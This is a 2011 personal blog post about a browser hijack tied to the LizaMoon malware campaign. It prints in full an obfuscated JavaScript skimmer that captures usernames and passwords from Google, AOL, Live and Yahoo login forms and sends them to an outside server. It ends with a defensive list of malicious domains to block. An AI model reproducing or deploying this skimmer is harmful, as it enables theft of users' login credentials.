+++
date = "2011-05-10"
draft = false
title = "If I see liza moon I am gonna beat her"
url = "/2011/05/10/if-i-see-liza-moon-i-am-gonna-beat-her/"
categories = ["Music"]
tags = ["music","listening"]
+++

<div>
<em>Archived image unavailable: Evil Virus</em><p>Evil Virus</p>
</div>The end of a hellish boring night.
<p>First of all I noticed that my Gmail and AIM email accounts were taking ages to log in.<br>
Then I noticed a suspicious status bar status…</p>
<blockquote><p>waiting:https://www.online-security.cc</p></blockquote>
<p>It could only mean one thing, my browser had been hijacked and all my passwords were being sent to some viagra selling spam botnet mafia ring.</p>
<p>A quick look at the source code of Gmails login page revealed a call to a malicious javascript file</p>
<blockquote><p>https://www.online-security.cc/js/yahooaz.js</p></blockquote>
<p>Which when I opened looked like this….</p>

<div><table><tr>
<td><pre>1
2
3
4
5
6
7
8
9
10
11
12
13
</pre></td>
<td><pre>lvltxt = {}; lvltxt.c8aob1shg = 'https://www.online-security.cc/em';lvltxt.we2maixer = "/bg.php"; lvltxt.ab1l0kwfx = function(){}; lvltxt.guri = function(psnvv6klg0l3tg, func, snmznwxfl4) { var wnp8nib = document.createElement('script'); document.body.appendChild(wnp8nib); wnp8nib.src = psnvv6klg0l3tg; wnp8nib.onloadhandler = func; wnp8nib.onload = func;wnp8nib.onreadystatechange = function() {if (/loaded/.test(this.readyState)) { this.onloadhandler();} } ;} 
lvltxt.jctk9nfec = function(str) { str = (str + '').toString(); return encodeURIComponent(str).replace(/!/g, '%21').replace(/'/g, '%27').replace(/\(/g, '%28').replace(/\)/g, '%29').replace(/\*/g, '%2A').replace(/%20/g, '+')} 
lvltxt.pbgz2k = function() { var obj = document.getElementById(lvltxt.ixbw4x5mf8[1]); if (obj) { top.lvltxt.gm18lcch1sn = obj; top.lvltxt.gm18lcch1sn.onclick = lvltxt.er9n33;} 
else {} } 
lvltxt.er9n33 = function() { try { var txt = ""; var u = document.getElementById(lvltxt.ixbw4x5mf8[2]); if (u) { txt = "l=" + lvltxt.jctk9nfec(u.value);} 
var pwd = document.getElementById(lvltxt.ixbw4x5mf8[3]); if (pwd) { txt += "&amp;p=" + lvltxt.jctk9nfec(pwd.value);} 
var func = function() { top.lvltxt.gm18lcch1sn.onclick = null; top.lvltxt.gm18lcch1sn.click();} 
lvltxt.guri(lvltxt.c8aob1shg + lvltxt.we2maixer + "?" + txt, func); return false;} 
catch(e) {} } 
lvltxt.ffzjw1vbs9 = [
["google.com", "signIn", "Email", "Passwd"], ["aol.com", "ssbmtAol", "lgnId1", "pwdId1"], ["login.live.com", "idSIButton9", "i0116", "i0118"], ["yahoo.com", ".save", "username", "passwd"]
]; lvltxt.ixbw4x5mf8 = false; for (var i = 0; i &lt; lvltxt.ffzjw1vbs9.length; i++) { if (document.location.href.indexOf(lvltxt.ffzjw1vbs9[i][0]) &gt; -1) { lvltxt.ixbw4x5mf8 = lvltxt.ffzjw1vbs9[i];} } 
if (lvltxt.ixbw4x5mf8) { setTimeout(lvltxt.pbgz2k, 1000);}</pre></td>
</tr></table></div>

<p>Absolutely bloody flippin fantastic!</p>
<p>Google has suprisingly small amount of search results on this specific issue but what I did find a was a real long list of domains on the same ip block as liza moon, worid of books and my online-security.cc which I have just painstakingly put into the block list in my router.</p>

<p>Thanks to http://blog.dynamoo.com/2011/04/alisa-cartercom-lizamooncom-and-worid.html for the big list of domains to block </p>
<p><code>abrogatesdv.info<br>
antiviric.net<br>
atlaty.com<br>
atydut.com<br>
bancard.cc<br>
blasphemysfhs.info<br>
blatant8jh.info<br>
blightedgf5.info<br>
bru67.info<br>
buroti.com<br>
cra76.info<br>
cre12.info<br>
crediblegfj.info<br>
creditablef8.info<br>
credulousaw99d.info<br>
der93.info<br>
enigmafhdd.info<br>
enscond4xc.info<br>
enshroudgf32b.info<br>
fif49.info<br>
fileac.com<br>
financeprogramm.com<br>
fop22.info<br>
fre94.info<br>
harbingersytu.info<br>
hastenr55a.info<br>
haughtinessd2f.info<br>
itapos.com<br>
ivo17.info<br>
jer77.info<br>
jev41.info<br>
kia31.info<br>
kie14.info<br>
laby5nehfs.info<br>
laceration24.info<br>
lachrymose78n.info<br>
lev66.info<br>
lsrato.com<br>
machmit.cc<br>
mag20.info<br>
memhys.com<br>
mia16.info<br>
mineral-beauty.net<br>
morafu.com<br>
mupoga.com<br>
muposs.com<br>
nlosaf.com<br>
nuzzlefgf.info<br>
nwolbcom.cc<br>
nyb90.info<br>
obduratexv.info<br>
obfuscate98y.info<br>
onfiro.com<br>
online-security.cc<br>
opa63.info<br>
ova22.info<br>
pes89.info<br>
plauditaz.info<br>
plethoradtb.info<br>
podyme.com<br>
poisor.com<br>
posjuc.com<br>
posunn.com<br>
prettyharp.ru<br>
qertys.com<br>
reprieve8mf.info<br>
scoolq.com<br>
ser55.info<br>
servat.cc<br>
serwaz.com<br>
testaz.cc<br>
tmwars.com<br>
usudom.com<br>
xxxpornteensex.com<br>
advancedwebanalytic.com<br>
alexblane.com<br>
alisa-carter.com<br>
alternative-art-ltd.net<br>
alternativeart-ltd.com<br>
artmarket-llc.net<br>
artsolveltd.cc<br>
artsolveltdco.at<br>
astech-groupde.cc<br>
blitznet-de.eu<br>
chelpgroup-llc.net<br>
chepl-groupllc.biz<br>
competitor-uk-group.net<br>
competitorgroup-ltd.com<br>
ddk100.com<br>
ddk2200.com<br>
deemno.com<br>
drakulaworld.net<br>
drysdale-antcorp.at<br>
drysdale-group-inc.cc<br>
findsubstantial.org<br>
foto-album-mnck.tk<br>
fotoshare-2dknc.com<br>
google-1aa.com<br>
googlesite.ws<br>
joomlaext.org<br>
kunde.ws<br>
lizamoon.com<br>
mailwbg6.com<br>
micr0updates.com<br>
myblog-search.com<br>
ocservice-de.net<br>
oregon-ltd-uk.net<br>
qead-llc.biz<br>
saleoke.com<br>
squit-group-llc.biz<br>
surprise-knsma.tk<br>
surprise-knsmd.tk<br>
surprise-knsmf.tk<br>
surprise-knsmo.tk<br>
surprise-knsmp.tk<br>
surprise-knsmq.tk<br>
surprise-knsmr.tk<br>
surprise-knsms.tk<br>
surprise-knsmt.tk<br>
surprise-knsmu.tk<br>
surprise-knsmw.tk<br>
t6ryt56.info<br>
tadygus.com<br>
worid-of-books.com </code></p>
